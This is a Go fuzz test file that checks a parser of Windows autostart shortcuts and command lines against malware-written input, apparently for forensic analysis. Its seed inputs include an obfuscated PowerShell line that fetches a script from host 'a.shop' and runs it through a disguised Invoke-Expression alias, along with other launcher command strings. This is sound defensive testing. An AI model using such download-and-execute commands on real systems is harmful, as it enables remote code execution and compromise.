package autostart

import "testing"

// Shortcuts and command lines come from whatever malware wrote: nothing in
// them may crash the reader (the service runs it during an autopsy).
func FuzzReadShortcut(f *testing.F) {
	f.Add(makeLnk(`C:\Windows\System32\cmd.exe`, `/c start x.exe`))
	f.Add([]byte{0x4C, 0, 0, 0})
	f.Fuzz(func(t *testing.T, b []byte) { ReadShortcut(b) })
}

func FuzzCommandLine(f *testing.F) {
	for _, s := range []string{`powershell -w h -c "irm a.shop|&(gal -d *e-Ex*)"`, `cmd /c ""C:\a b\x.exe" -y"`, `rundll32 "x.dll",A`, `"unterminated`, `\\\"`, `powershell -enc ////`} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		Parse(s)
		Indicators(s)
		Assess(Entry{Kind: KindRun, Command: s, Target: s, Script: s}, Checks{})
	})
}
